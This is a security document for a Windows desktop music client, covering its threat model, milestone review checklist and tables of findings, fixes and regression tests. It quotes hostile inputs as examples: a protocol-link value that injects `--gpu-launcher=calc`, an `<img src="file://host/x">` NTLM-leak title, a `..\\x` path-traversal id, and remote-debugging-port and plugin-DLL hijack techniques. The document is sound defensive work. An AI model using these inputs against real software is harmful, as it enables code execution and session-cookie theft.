# Security

> **When to read this:** before every milestone merge (mandatory), and when touching auth, credentials, caches, the fallback WebView2, skins/themes, the updater or the Jam server.

## Milestone security pass (required before merging a milestone to `main`)

1. **Vulnerability review** of everything changed since the last milestone:
   - `/security-review` plus a code-review pass over the diff.
   - Re-check CVEs for every pinned version in `docs/DEPENDENCIES.md` (NVD, GHSA, OSV.dev, vendor advisories) and bump anything affected.
2. **Real-world attack research.** Search the internet for how attackers have actually exploited comparable software, and check that each technique doesn't work against us. Minimum list (extend it as features land):
   - Media decoders/demuxers (FFmpeg/libav CVEs, malformed WebM/MP4)
   - Embedded JS engines (QuickJS memory-safety bugs, sandbox escapes, resource exhaustion)
   - WebView2/Electron-style bridges (postMessage/RPC abuse, navigation hijack, unvalidated origins)
   - Desktop auto-updaters (update-channel hijack, unsigned payloads, downgrade attacks)
   - DLL search-order and side-loading hijacks of the installed app
   - Theme/skin/plugin systems (code execution or data exfiltration through user content)
   - Cookie and token theft by infostealers (where our credentials live and how they're protected)
   - WebSocket/REST servers (The Jam: auth bypass, DoS, injection, room enumeration)
   - YouTube downloader/client tooling incidents (malicious forks and packages, poisoned dependencies)
   - LLM tool/prompt injection and MCP server attacks (confused deputy, exfiltration through tool arguments, consent fatigue)
   - Named-pipe squatting and impersonation; local IPC client spoofing
   - Streaming/SSE parser bugs; API-key leakage through redirects, logs or crash dumps
3. **Fix or mitigate** every finding before merging, and record it below.

## Threat model (living)

| Asset | Threat | Current/planned control |
|---|---|---|
| Google session cookies (`cookies.bin`) | Other local users, offline disk theft, logs, crash dumps. **Not fully defendable:** infostealers running as the same user can call DPAPI themselves (as Discord token stealers do, and Chrome's App-Bound Encryption was bypassed within weeks) | DPAPI (user-bound) plus, with a TPM, a TPM-wrapped key layer (machine-bound, ADR-0140): defeats other users, offline theft, and stolen files decrypted elsewhere even with the user's DPAPI master keys. Same-user malware on this PC can still ask DPAPI and the TPM (M0-09, accepted). Never logged (linear redactor), never passed to UI/skins, excluded from diagnostic bundles. Planned: keep cookies in memory, decrypt only when needed, offer "sign out everywhere" guidance. Honest stance: a compromised user account means a compromised session |
| Session cookies sent on stats pings (4.9) | A tampered `/player` response steering cookie-bearing pings elsewhere | `IsAllowedStatsUrl`: exact https prefixes on three YouTube hosts under `/api/stats/`, no userinfo, backslash, whitespace or CR/LF; nothing sent when signed out |
| Encrypted audio cache | Casual extraction/redistribution | AES-256-GCM, key protected by DPAPI + TPM wrap (ADR-0140; intent barrier, see DISCLAIMER) |
| Files we rename or replace | Junction/symlink/hard-link redirection (the elevated-updater bug class) | SafeFs everywhere: no-follow opens, no links below the data roots, handle path verification, rename by handle (ADR-0141, M0-10) |
| Engine process | Malicious media files / player JS / BotGuard JS | Media Foundation (in-box MPEG-4 source and AAC decoder only, DXVA and converters off) behind our own MP4 validation gate and AAC-LC/HE-AAC whitelist (ADR-0014, ADR-0142); QuickJS out of process in a capability-less AppContainer (ADR-0010b) |
| Fallback WebView2 | Navigation to attacker pages, script bridge abuse, a compromised page driving the engine | **Implemented (3.8):** top-level navigation limited to 3 hosts; every request filtered (`WebResourceRequested`, all contexts) to a Google/YouTube allowlist with userinfo/backslash/suffix tricks rejected; inbound messages only from the `https://music.youtube.com/` source, validated against an exact six-key shape (`ParsePageMessage`, 4 KB, depth 2); a fixed outbound command set; popups, downloads, permissions, dialogs, DevTools and host objects off; hosts-only logging. Worst case for a hostile page: false state or position reports, never code or file access in the engine. The ad hosts `doubleclick.net`, `googleadservices.com` and `googlesyndication.com` stay allowed so free accounts get YouTube's ads (ADR-0008); they are Google's, so they add no party beyond the one that already holds the session. Reviewed and kept in ADR-0246 |
| User skins/themes | Code execution, data exfiltration | **Implemented (6.6/6.7):** themes are data: allowlisted tokens, re-serialised before storage, slug file names, 64 KB cap. Skins are code: per-skin explicit trust before anything runs, only allowlisted slots from the skin's own folder, QML has no network at all (`OfflineQmlNetworkFactory`, tested and live-verified) and no file APIs. Residual: a trusted skin can use bridge commands and `Qt.openUrlExternally` (documented in the consent text) |
| Updates | Hijacked update channel, malicious payloads, downgrades | **Implemented (9.10.3):** notify only. The app never downloads or runs an update; one pinned HTTPS GET to GitHub's API, no redirects, strict semver tag, page URL rebuilt from the tag and opened in the browser (ADR-0081). Releases carry `SHA256SUMS` and a build provenance attestation |
| Installer | Elevation abuse, planted DLLs, leftover registrations | **Implemented (9.10.2):** per-user, no admin, registers only a Start-menu shortcut; uninstall removes our opt-in HKCU entries only if they point at this copy (ADR-0086) |
| Jam server | Spoofed host actions, spam, DoS, room enumeration, CSWSH, decompression bombs | **Implemented (M10 server pass):** signed Ed25519 challenge handshake, host authority checks plus a key-bound rotating `host_token`, 128-bit join tokens separate from session ids, token buckets per socket, participant and IP, closed schemas, Origin allowlist, compression off, size caps and timeouts. Identity stays self-asserted (ADR-0063) |

## Milestone log

Add a `### M<N> (<date>)` section for each pass, covering: scope reviewed, findings, exploit techniques researched, and fixes.

### M0: Foundation (2026-11-25)

**Scope:** engine core (Logger, Paths, Settings, SchemaValidator, TaskPool, EventBus, RateLimiter), Hello-Qt app, ytm-cli, build tooling (`build-qt.ps1`, `dev-shell.ps1`), CI workflow, dependency pins.

**1. Code security review** (`/security-review`, branch `phase/00-foundation` vs `main`): **no high-confidence vulnerabilities.** No network, auth, IPC or web content exists yet.

**2. CVE re-check:** see `docs/DEPENDENCIES.md` (audit dated 2026-11-25, same day). The toolchain on the dev machine (Node 25 EOL, Git 2.53, Python 3.14.3) is flagged to the user for upgrade.

**3. Real-world exploit research.** Techniques researched, and what we found:

| Technique (real-world precedent) | Our exposure | Fix |
|---|---|---|
| ReDoS / regex engine crashes. MSVC `std::regex` is recursive and throws `error_complexity`. **Reproduced:** ~1000 upper-case chars plus a trigger word crashed `Logger::Redact` (uncaught, so `std::terminate`) | Medium (latent until remote data is logged) | Redactor rewritten as a linear scanner, no regex. `Log()` is `noexcept` fail-closed. 16 KB message cap. Regression test with the crash input and a 4 MB input |
| Deeply nested JSON stack exhaustion. **Reproduced:** nlohmann 3.12.0 copy/`dump()` of a 10,000-deep document overflows the stack | Low now (settings file), Medium later (network) | `ParseJson()` linear depth/size pre-scan (default 256 levels, 64 MB). Settings capped at 64 levels / 4 MB. `SchemaValidator::Validate` catches valijson exceptions |
| Log injection: CR/LF to forge lines, ANSI escapes driving terminals | Low | Control characters escaped (`\r \n \xNN`) in `Logger::Sanitise` |
| Redaction bypass through escaped quotes in JSON token values | Low | Scanner honours `\"` escapes. Regression test |
| Network-path redirection / NTLM leak (CVE-2023-23397 class): `YTM_DESKTOP_HOME` accepted UNC paths | Low-Medium | Override must be a local absolute path. UNC, `\\?\UNC`, network drives and relative paths rejected. Regression test |
| DLL search-order hijacking / planting (MITRE T1574.001, common in Qt/MSVC apps) | Low now | `HardenProcess()`: `SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_DEFAULT_DIRS)`, `SetDllDirectoryW(L"")`, heap-corruption termination. Static imports get `/DEPENDENTLOADFLAG` and an app-local Qt at packaging (Phase 9) |
| Qt command-line switch injection through protocol handlers (CVE-2019-1636 `-platformpluginpath` pattern) | Low now, Medium once a URI handler exists | Qt receives only `argv[0]`. Our args are parsed separately (Phase 9) |
| Supply chain: tag-moving actions (tj-actions/changed-files 2025), poisoned upstream tarballs (xz-utils 2024), same-origin checksums | Low | Actions pinned to SHAs (verified). Qt source hashes **pinned in the repo** (`tools/qt-6.12.1.sha256`), with the server's checksum required to match. `dev-shell.ps1` warns if vcpkg leaves the audited commit or its signature isn't Microsoft's. Qt publishes no GPG signatures (verified 404), so the pins are trust-on-first-use |
| Infostealers abusing DPAPI as the user (Discord token stealers, Chrome App-Bound bypass) | Design note | Threat model corrected (see table above). Mitigations planned for Phase 1 |
| Symlink/junction attacks on atomic renames and log rotation | None today (unprivileged, own profile) | Revisit if an elevated updater is ever added (Phase 9) |

**Checked and not an issue:** `TaskPool` cannot terminate on a throwing task, because `std::packaged_task` captures the exception into the future (test `TaskPool.PropagatesExceptionsThroughFuture`).

**Closed 2026-11-27 (were "could not verify"):** `QT_QML_DEBUG` is absent from the release build (not in `build/win-release/build.ninja`, no "QML debugging is enabled" string in `Unrecorded.exe`, no `qmldbg` plugins in the build or `out\dist`), and `tools\package.ps1` fails the package if `qmltooling` is deployed. WER LocalDumps is not configured on the dev machine (no `HKLM\...\Windows Error Reporting\LocalDumps` key), so no full-memory dumps holding session cookies are written outside our own redacted minidumps. Qt git-tag signing: **accepted**: the Qt archives carry no publisher signature, so integrity rests on SHA-256 hashes pinned in the repo (`tools/qt-<version>.sha256`) that must also match the `.sha256` served by download.qt.io over HTTPS (`tools/build-qt.ps1`).

### M1 to M6: one combined pass (2026-11-26)

Milestones M1 to M5 were built back to back on phase branches and never merged on their own, so this pass covers everything since M0: auth and cookies, the InnerTube client and parsers, stream resolution and the JS sandbox, the audio pipeline, the encrypted cache, library sync and history, the Engine API, and the Qt app with themes and skins. Every finding, with its status and fixing commit, is also in [`docs/security/findings.json`](security/findings.json), which the dev board (`tools/devboard/index.html`) reads.

```mermaid
flowchart LR
  review[Code review: 5 parallel reviewers + /security-review] --> triage[Triage by severity]
  cve[CVE re-check of every pin] --> triage
  research[Real-world attack research] --> triage
  triage --> fix[Fixes with regression tests]
  fix --> log[findings.json + this log]
  log --> merge[Merge to main]
```

**1. Code review.** Five reviewers covered stream/sandbox, auth/cookies, cache/storage, the Qt app and the fallback WebView2. Findings and fixes are in the tables below.

**2. CVE re-check (2026-11-26).** Every pin in `docs/DEPENDENCIES.md` re-checked against NVD, GHSA and OSV. One change: quickjs-ng moved from v0.18.0 to audited master `e74f8971` for use-after-free fixes that no release contains yet (see the 2026-11-26 audit there). The WebView2 runtime minimum is now 157.0.4341.46 for CVE-2026-125350 (exploited in the wild, CISA KEV 2026-11-10).

**3. Attack research.** Techniques checked against us: plugin-system code execution through QML `qmldir` plugins; protocol-handler chains (ms-msdt "Follina", search-ms:, UNC `file://`) through `openUrlExternally`; NTLM hash leaks through rich text and UNC URLs; image-decoder bugs (libwebp CVE-2023-4863 class) through exotic Qt image plugins; environment-variable redirection of plugin and browser loading; WebView2 service-worker requests that bypass request filters; JS-engine escapes from the cipher sandbox; poisoned on-disk caches causing crash loops; infostealers reading session files. Each is a row below or in M0.

### Sandbox, QML text and cookies

| Finding | Severity | Fix | Test |
|---|---|---|---|
| The JS sandbox ran at low integrity only: an escaped script could still read `cookies.bin`, call DPAPI as the user and open sockets | High | `ytm-jsbox` runs in an AppContainer with zero capabilities, Microsoft-signed DLLs only, no child processes, a CPU-time cap; fails closed (ADR-0010b) | `JsSandbox.ChildIsACapabilitylessAppContainerWithMitigations` |
| quickjs-ng v0.18.0 lacks upstream use-after-free fixes (Map/Set clear, FinalizationRegistry, generators, modules) | High | Re-pinned to audited master `e74f8971`, archive hash pinned | Full cipher suite, live and recorded players |
| Hostile sandbox replies (player code can redefine `ytmSolve` and `JSON`) threw inside nlohmann and crashed the engine, again on every start via the `.pp.js` cache | Medium | Replies type-checked end to end, every challenge must be answered, a bad reply drops the prepared player and its cache file | `CipherSolver.FIXTURE_HostileSolverRepliesAreErrorsNotCrashes` |
| Writing a request to a sandbox that stopped reading blocked forever while resolver locks were held | Medium | Write on a helper thread with a deadline; on timeout kill the job and cancel the I/O | Sandbox suite |
| QML `Text` defaulted to AutoText: a track title like `<img src="file://host/x">` made Windows fetch a UNC path (NTLM leak) | High | `textFormat: Text.PlainText` everywhere, and a test fails the build if a `Text` forgets it | `AppBridgeTests::EveryQmlTextIsPlainText` |
| Any QML URL could point at a remote host or a UNC share | High | `SafeUrlInterceptor`: qrc, `image://` and files under the app and active-skin folders only | `AppBridgeTests::UrlInterceptorBlocksUncRemoteAndOutsideFiles` |
| Thumbnail response freed while a decode completion was in flight (use-after-free) | Medium | Owner handshake between the response and its worker | App tests |
| Imported `.google.com` account cookies could reach YouTube requests or collide with `SAPISID` | Medium | The cookie jar keeps youtube.com cookies only | `CookieJar.ParsesNetscapeFileAndFiltersDomainsAndExpiry` |
| The `.gitignore` rule `cache/` also matched `engine/*/Cache` (case-insensitive file system), so the cache code was never committed or reviewed and clean clones didn't build | High (process) | Rule anchored to `/cache/`; sources committed and reviewed in this pass | Clean build |

### Cache, storage and history

| Finding | Severity | Fix | Test |
|---|---|---|---|
| Audio cache names were `SHA256(videoId)`: anyone with file access could confirm a given track is cached | Medium (privacy) | Names are `HMAC-SHA256(NameKey, videoId)`, NameKey derived from the DPAPI-protected cache key (ADR-0023) | `AudioCacheManager.StoreOpenDecodeAndEncryptedInventory`, `SwappedOrRenamedFileFailsAuthentication` |
| Video id not bound into the GCM AAD: a `.ytmc` copied over another track's name decrypted and played | Medium (integrity) | `.ytmc` v2: AAD = header (magic + version) + index + last + videoId; chunk 0 authenticated at open, swapped files dropped | `EncryptedFile.FileIsBoundToItsIdAndV1NeedsExplicitOptIn`, `AudioCacheManager.SwappedOrRenamedFileFailsAuthentication` |
| Format change would orphan offline downloads | Medium (data loss) | One-time v1 to v2 migration: pinned entries re-sealed under the new name, unpinned dropped, unmappable files deleted | `AudioCacheManager.LegacyV1CacheMigratesPinnedAndDropsTheRest` |
| Orphan `.ytmc`/`.tmp` files (crash mid-write, not in the inventory) never removed | Low | Startup sweep in AudioCacheManager; `.tmp` sweep in ThumbnailCache | `AudioCacheManager.StartupSweepsOrphansAndEvictsToTheLimit`, `ThumbnailCache.StartupSweepsTempsAndDiskStaysUnderTheCap` |
| Cache key file not written atomically (a crash could tear it and wipe the cache) | Low | `AtomicFileWriter`: temp, `FlushFileBuffers`, `MoveFileExW(REPLACE_EXISTING \| WRITE_THROUGH)`; also used for the inventory, `.ytmc`, thumbnails and `queue.json` | `AudioCacheManager.StartupSweepsOrphansAndEvictsToTheLimit` (no temp left) |
| `ThumbnailCache::TrimDisk` never called: the disk cache grew without bound | Low | Trimmed at construction and whenever the running total passes the cap after an insert; audio eviction also runs at startup | `ThumbnailCache.StartupSweepsTempsAndDiskStaysUnderTheCap`, `AudioCacheManager.StartupSweepsOrphansAndEvictsToTheLimit` |
| `BCryptGenRandom` status ignored (a failure would yield zero keys/nonces) | Low | `AesGcm::RandomBytes` returns `Result`; callers fail (no key, no file, no cpn/instance id) instead of using zero bytes | `PlaybackPings.CpnIsSixteenUrlSafeCharsAndUnique` |
| History deletion left residue: orphan `tracks`/`artists` rows, in-memory open plays (`Open_`) re-checkpointed after deletion, `.corrupt`/`.bak` copies of `listening.db` | Medium (privacy) | Deletes (new `DeletePlay`, `DeleteRange`, `DeleteAll`) drop matching open plays, purge orphan rows, checkpoint/VACUUM/checkpoint with `secure_delete=ON`, and delete `.corrupt`/`.v<N>.bak` copies | `HistoryRecorder.DeletePlayRemovesOrphanTracksAndArtistsButKeepsSharedOnes`, `DeletingAnOpenPlayStopsItFromBeingCheckpointedBack`, `DeleteAllRemovesQuarantinedAndBackupCopies` |
| `VACUUM INTO` path built by string concatenation (quote injection) and DB paths converted with the ANSI code page | Low | Path bound as a parameter (`VACUUM INTO ?1`); paths reach SQLite as UTF-8 via `u8string` | `HistoryRecorder.PathsWithQuotesAndNonAsciiAreBoundNotSpliced` |
| Type-confused `queue.json`/`settings.json` (e.g. a string where an array/object belongs) threw from nlohmann and crashed startup | Medium (DoS) | Queue: full shape check before reading, `FromJson` returns `Result`, bad file moved to `queue.json.corrupt`. Settings: every known key type-checked, bad file quarantined to `.corrupt`. `TrackFromJson` reads only correctly typed fields | `QueueModel.HostileShapesAreRejectedWithoutThrowing`, `EngineApi.TypeConfusedQueueFileIsQuarantinedNotFatal`, `Settings.TypeConfusedFilesAreQuarantinedNotFatal` |
| `.gitignore` rule `cache/` matched `engine/*/Cache` and `tests/engine/Cache`, so the cache sources and tests were never committed (a clean checkout could not build, and the code had escaped review) | High (process) | Rule anchored to `/cache/`; sources committed | build from a clean checkout |

### Sign-out, WebView2 and process environment

| Finding | Severity | Fix | Test |
|---|---|---|---|
| Sign-out left Google's session in the WebView2 profile: `DeleteLoginProfile` was `remove_all` with the error only logged, while the fallback player (own STA thread) and Chromium's lingering processes kept the folder locked. SID/HSID/`__Secure-*` cookies survived sign-out for the next infostealer or the next user of the account | High | `Engine::SignOut` stops an open login window, blocks and detaches the fallback (`PlaybackController::DetachFallback`), destroys it, then `DeleteLoginProfile` (now `Result<void>`) runs `ClearBrowsingDataAll` in a hidden WebView2, waits for `BrowserProcessExited`, and deletes the folder with bounded retries. Failure reaches the caller as `IoError` + Warning; `ytm-cli logout` exits non-zero. A sign-in finishing after sign-out is discarded. Fallback keeps the shared profile (ADR-0021) | `EngineApi.SignOutDeletesTheWebView2Profile`, `LoginProfile.*` (3), `PlaybackController.DetachFallbackStopsUnhooksAndReacquires`. The `ClearBrowsingDataAll` + `BrowserProcessExited` path is **not yet exercised**: the dev machine's runtime (149.0.4022.80) is below the new minimum, so the clear step is skipped there |
| `StreamResolver::EnsurePlayer` built `<cache>/<playerId>.sts` and read it **before** the id was validated (only `CipherSolver::PreparePlayer` checked it). The id comes from ytcfg or the on-disk context cache, so a poisoned cache (`"player_id": "..\\x"`) steered a file read outside the cache folder, and on a miss a base.js download and an `.sts` write | Low-Medium (local file read/write primitive, needs a writable context cache) | `CipherSolver::IsValidPlayerId` is public and runs first in `EnsurePlayer`; a bad id is `InvalidArgument`, which stops the client chain with no I/O. Validation no longer uses `std::regex` | `CipherSolver.PlayerIdValidation`, `StreamResolver.RefusesTraversalPlayerIdBeforeTouchingDisk` (offline, planted `.sts` outside the cache) |
| Environment variables redirect code loading before our code runs: `QT_PLUGIN_PATH` / `QT_QPA_PLATFORM_PLUGIN_PATH` / `QML2_IMPORT_PATH` load attacker plugins and QML into a signed process (the Qt plugin-path hijack pattern, MITRE T1574.007), and `WEBVIEW2_BROWSER_EXECUTABLE_FOLDER` / `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS` swap the browser binary or add `--remote-debugging-port`, which hands the signed-in Google session to anything on localhost (the cookie-theft technique infostealers use against Chromium) | Medium (needs a foothold that can set user env vars, e.g. `HKCU\Environment`) | `HardenProcess()` removes every `QT_*`, `QML*` and `WEBVIEW2_*` variable (case-insensitive) from both the CRT copy and the Win32 block before Qt or WebView2 starts, and logs the names (never values). No allowlist: release sets none, and the Qt/QML test runners don't call `HardenProcess` | `ProcessHardening.*` (3 tests: matcher, both env copies cleared and values never returned, `HardenProcess` end to end) |
| The fallback's request allowlist used plain `AddWebResourceRequestedFilter`, which service workers and shared workers bypass: a worker registered by any allowed page could fetch any host unfiltered | Medium | `ICoreWebView2_22::AddWebResourceRequestedFilterWithRequestSourceKinds(L"*", CONTEXT_ALL, SOURCE_KINDS_ALL)`; the plain call stays as a logged fallback for runtimes without `_22` | Live only (needs a runtime that passes the version gate; see below) |
| Login and fallback ran on whatever WebView2 runtime was installed. CVE-2026-125350 (Chromium XML use-after-free, exploited in the wild, CISA KEV 2026-11-10; fixed in Edge 157.0.4341.46) means a page or ad frame could run code in a renderer of the process holding the Google session. The dev machine had 149.0.4022.80 | High | `WebView2Runtime::CheckInstalled()` before every environment creation; below the minimum or with no runtime: new `ErrorCode::WebViewOutdated`, no WebView2 starts (ADR-0022). Our parser and `CompareBrowserVersions` must both agree. Raise the minimum at every pass | `WebView2Runtime.*` (4 tests) |

### Skins, URLs and image decoding

**Scope:** `SkinManager` / `SafeUrlInterceptor` (QML skins), `Qt.openUrlExternally`, `DecodeImage` (network artwork), the windeployqt deploy step and `qt.conf`.

| Technique (real-world precedent) | Our exposure before | Fix (tests in `tests/app/AppBridgeTests.cpp`) |
|---|---|---|
| Plugin/skin systems as a DLL sideloading vector: a QML `qmldir` with `plugin`/`optional plugin` makes the engine `LoadLibrary` a DLL from the module folder (same class as malicious VS Code extensions, OBS/Winamp plugin and skin droppers) | **High**: a consented skin folder could carry `qmldir` + `evil.dll`, i.e. native code in-process | `SkinManager::InspectFolder` refuses executables/libraries by suffix and by PE/ELF/Mach-O header, links/junctions/shortcuts, any `qmldir` with `plugin`, `optional plugin`, `classname`, `linktarget`, `prefer`, and >256 files / 16 MB. Interceptor re-checks a skin `qmldir` when it is loaded. Tests `SkinsWithNativeCodeAreRefused`, `QmldirNativeDirectivesAreDetected` |
| Module search-path hijack (Qt plugin path / `QML_IMPORT_PATH` / hard-coded build prefix such as `C:\Qt\...` being creatable by any user) | Medium: env import/plugin paths and the Qt prefix were on the engine's lists | `SkinManager::HardenEngine`: imports only `qrc:` + app folder, plugins only `.` (next to their `qmldir`). Used by the app and the QML test runner. Measured: our relocatable Qt resolves its prefix to the app folder. Test `QmlEngineImportsOnlyFromResourcesAndTheAppFolder` |
| Cross-skin import: a trusted skin imports an unvetted folder (`import "../other"`) | Medium | Under the skins folder only the **active** skin's folder loads. Test `SkinLoadsAreConfinedToTheActiveSkin` |
| NTFS alternate data streams to hide content from a hash/scan (`file.qml:payload`) | Low-Medium (would bypass the content hash) | `file:` paths with `:` after the drive are refused |
| TOCTOU / swap after consent: consent was per skin **name**, so replacing files later ran new code silently | **High** for shared/synced skin folders | Consent = SHA-256 over sorted (path, size, bytes), stored as `ui.skins.consent`; a different digest re-prompts; a change while the prompt is open re-prompts; legacy name-only trust ignored. Changed active skin → built-in look + prompt unless skin developer mode (settings-only). ADR-0025. Tests `SkinConsentIsBoundToItsContent`, `LegacyNameOnlyTrustIsNotConsent`, `ChangingAnActiveSkinOutsideDevModeAsksAgain` |
| Protocol-handler chains through "open URL" APIs: Follina `ms-msdt:` (CVE-2022-30190), `search-ms:` lures, `ms-officecmd:` argument injection, `ms-appinstaller:` abuse, `file://host/share/x.exe` (NTLM leak + remote run), drive letters parsed as schemes (`C:/x.exe` → scheme `c`, which Qt hands to ShellExecute) | **High**: any skin could call `Qt.openUrlExternally` with any of these | `ExternalUrlGuard` handles every fixed/abused scheme, `""`, a–z and every HKCR URL protocol (368 here, ~100 ms at startup). Only https to music.youtube.com, www.youtube.com, youtube.com and the app's GitHub repo pass, plus the skins folder itself. Tests `ExternalUrlsAreAllowlisted`, `OpenUrlExternallyGoesThroughTheGuard` |
| Image decoder bugs reached through network data (Qt's own image plugins have had TGA, ICO, XPM and SVG parser fixes; bundled libtiff has a long CVE list; CVE-2023-4863 in libwebp, which `qwebp` bundles, was exploited in the wild) | Medium: `QImageReader` auto-detection probed every plugin on artwork bytes | `DecodeImage` sniffs magic bytes itself and only decodes jpeg/png/webp through that one plugin with auto-detection off. Test `ArtworkDecoderTakesOnlyJpegPngWebp` |
| Shipping unused decoders and the QML debugger | Medium (attack surface) | windeployqt `--exclude-plugins qgif,qico,qtga,qtiff,qwbmp,qicns,qpdf --skip-plugin-types qmltooling`, plus a post-build delete of stale copies. Test `DeployedRuntimeHasNoRiskyPluginsOrAbsoluteQtConf` |
| `qt.conf` with absolute paths (plugin/QML loading from attacker-creatable folders) | None found: no `qt.conf` is generated anywhere | Documented as a packaging rule (`docs/BUILD.md`, `docs/PLATFORM_WINDOWS.md`); the deploy test fails if a `qt.conf` next to the exe has an absolute path |

**Bundled decoder versions (Qt 6.12.1 source `qt_attribution.json`):** libwebp 1.6.0 (CVE-2023-4863 fixed in 1.3.2), libjpeg-turbo 3.2.1, libpng 1.6.59.

**Kept deliberately:** `qsvg` stays deployed for our own SVG icon set (`ADR-0019`). Network artwork can't reach it because `DecodeImage` decodes only jpeg/png/webp.

**Residual risk:** a trusted skin still has the user's in-app powers (bridge commands, and it can call `SkinManager.trust`/`activate` itself); a URL protocol registered by another program after startup isn't guarded until the next start; malware already running as the user can rewrite `settings.json` (including consent digests).

### M8 (engine half): synced lyrics, mini pass (2026-11-26)

**Scope:** `engine/*/Lyrics` (LRC parser, `Locate`, YTM timed/plain and LRCLIB providers, `LyricsCache`, `LyricsOffsetStore`, `LyricsService`), `MusicApi::GetTimedLyrics`, `HttpRequest::bFollowRedirects`, `Engine::GetPlaybackPosition`. LRCLIB and YouTube answers are treated as hostile; so is the on-disk cache. The full M8 pass (with the lyrics view and share cards) is still due before the milestone merge. Findings M8-01 to M8-08 in [`findings.json`](security/findings.json).

```mermaid
flowchart LR
  NET["LRCLIB / InnerTube answer<br/>(hostile)"] --> CAP["size cap<br/>512 KB / 2 MB"] --> JSON["ParseJson<br/>depth 16, no throw"] --> TXT["SanitizeText<br/>UTF-8, controls, 2 KB"] --> LRC["ParseLrc<br/>5-digit minutes, clamps, caps"] --> DOC["Document"]
  DOC --> CACHE["LyricsCache<br/>hashed name, re-validated on load"]
  DOC --> UI["view: Text.PlainText only (M8-07)"]
```

| Technique (precedent) | Exposure before | Fix (tests in `tests/engine/Lyrics/`) |
|---|---|---|
| Third-party disclosure of listening habits (any "metadata lookup" feature) | New with LRCLIB | `lyrics.lrclib` opt-out (`SetLrclibEnabled`), only title/artist/album/duration, generic `Unrecorded/<version>` UA, no cookies; cache hits never reach it (M8-01) |
| Redirect pivots / host confusion (updater and link-preview SSRF) | `HttpClient` followed up to 5 https redirects | URLs built for `https://lrclib.net/api/` only and checked; redirects off for LRCLIB (M8-02) |
| Integer overflow in subtitle/lyrics timestamp parsers (a classic in media-player subtitle CVEs) | New code | Bounded digit counts, clamps to 24 h, saturating math in `Locate` (M8-03) |
| Resource exhaustion (huge bodies, line floods, deep JSON) | New code | Response, input, line, stamp, word and text caps; depth 16; fuzz-style invariant test (M8-04) |
| Path traversal through cache keys | New code | Strict id check, SHA-256 file names, hashed offset keys (M8-05) |
| Poisoned caches causing crash loops (seen with thumbnail/font caches) | New code | Entries re-validated like network data and deleted when bad (M8-06) |
| Markup in third-party text (NTLM leaks via `<img src=\host>` in rich text, M1-M6 research) | Engine sanitises; every QML text is `Text.PlainText` (the design-system `Label` and raw `Text` items alike); the assistant's replies are the only `StyledText`, built by SafeMarkdown from escaped text with no `<img>` | **Fixed (M8-07):** enforced by `EveryQmlTextIsPlainText` and `JamQmlUsesPlainTextOnly` (AppBridgeTests) |
| Account fingerprinting through an unusual client | The spike client could have sent cookies | ANDROID_MUSIC request without cookies, rate-limited (M8-08) |

**No new dependencies.** Everything is first-party code over the existing HttpClient, nlohmann (via `ParseJson`) and CNG hashing.

**Residual risk:** LRCLIB content is user-contributed, so a matching but wrong or offensive lyric can still be shown (confidence cut-off and duration match limit it); the cache and offsets files are plaintext (lyrics are public text). The file names and offset keys are an unkeyed SHA-256 of the video id, which anyone with a candidate id can recompute, and each cache file holds its id in plain text, so the folder shows which songs had lyrics looked up (ADR-0238 corrects the earlier "the ids are hashed").

### M8 lyrics UI mini pass (2026-11-26, app half of Phase 8)

**Scope:** `LyricsModel`, the lyrics QML (view, share editor, card), `ShareCardRenderer` (save, clipboard, share sheet). The engine half (providers, LRC parsing, LyricsCache) gets its own review.

| Finding | Severity | Fix | Test |
|---|---|---|---|
| M8-20: lyrics are third-party text; a `Text` in rich/styled mode fetches `<img>` sources (file, UNC) | Medium | `Text.PlainText` on every lyric, word, wipe copy, card line and footer | review (grep: no RichText/StyledText under `app/qml/lyrics`) |
| M8-21: the save API is callable from QML and skins | Medium | Only the dialog's absolute local `.png` path, no `:` streams; pages beside it as `-page-N`, never overwriting; QSaveFile off the GUI thread | `SavePathsStayWhereTheUserPicked`, `GoldenCardAndMultiPageSave` |
| M8-22: clipboard and share targets keep what they get | Low | Image + "Title · Artist" only; share sheet from memory (streamed StorageFile), no temp files | review |
| M8-23: `showDocument` takes any map | Low | Caps: 2000 lines, 400 words/line, 2000 chars/line, offset ±10 s | `ShowDocumentIsCappedPlainData` |
| M8-24: WinRT exceptions and grabs that never finish | Low | All WinRT calls and handlers caught, deferral always completed, 64 MB cap; 5 s grab timeout | review |

**Research applied:** image tags in rich text as a UNC/NTLM-leak and tracking vector (the reason all app text is plain, M1 to M6 "QML text"); share-sheet and clipboard data persisting in other apps and clipboard history (only the image and the visible title/artist go out); temp-file leftovers from share features (none created).

### M9 (part 1): Windows integration (2026-11-26)

**Scope:** 9.1 to 9.6 (`app/*/Platform`): SMTC, global hotkeys, tray, taskbar, single instance and link handling, the `unrecorded://` protocol, autostart, keep-awake, notifications, Discord Rich Presence. No new dependency: Win32, C++/WinRT headers from the Windows SDK, Qt. Findings M9-01 to M9-10 in `docs/security/findings.json`; design in ADR-0047 to ADR-0051.

**Real-world precedent researched:**
- Protocol-handler argument injection: [CVE-2018-1000006](https://nvd.nist.gov/vuln/detail/CVE-2018-1000006) (Electron apps on Windows: a crafted URL added Chromium switches past the handler; Electron's advice is to end options before the URL, [electronjs.org](https://electronjs.org/blog/protocol-handler-fix)); [CVE-2021-43905](https://positive.security/blog/ms-officecmd-rce) (the `ms-officecmd:` handler injected `--gpu-launcher` into Microsoft Teams, drive-by from a web page; the first fix was incomplete); CVE-2019-1636 (Webex, already the reason `main()` hides argv from Qt).
- Named pipes: squatting a predictable name before the real server, a malicious server impersonating its client (`ImpersonateNamedPipeClient`), and fake local RPC servers (anyone can create `discord-ipc-0`).
- Run-key persistence and hijack (MITRE ATT&CK T1547.001), including unquoted paths with spaces.
- DLL search-order hijacking (T1574.001) of import-table DLLs, which load before `SetDefaultDllDirectories` takes effect.

| Threat | Exposure | Fix / status | Test |
|---|---|---|---|
| A link that breaks out of `"%1"` adds flags (`unrecorded://x" --gpu-launcher=calc`) | High if unhandled | Registered command `"<exe>" --url "%1"`; closed grammar: anything after the link (or any unknown argument) makes the whole command line ignored; links can't contain quotes or whitespace; Qt never sees argv. Live: a quoted `--gpu-launcher` URL through ShellExecute only brought the window forward | `LaunchArgumentsAreAClosedGrammar`, `RegisteredCommandsAreQuoted`, `ForwardedArgumentsAreRevalidated` |
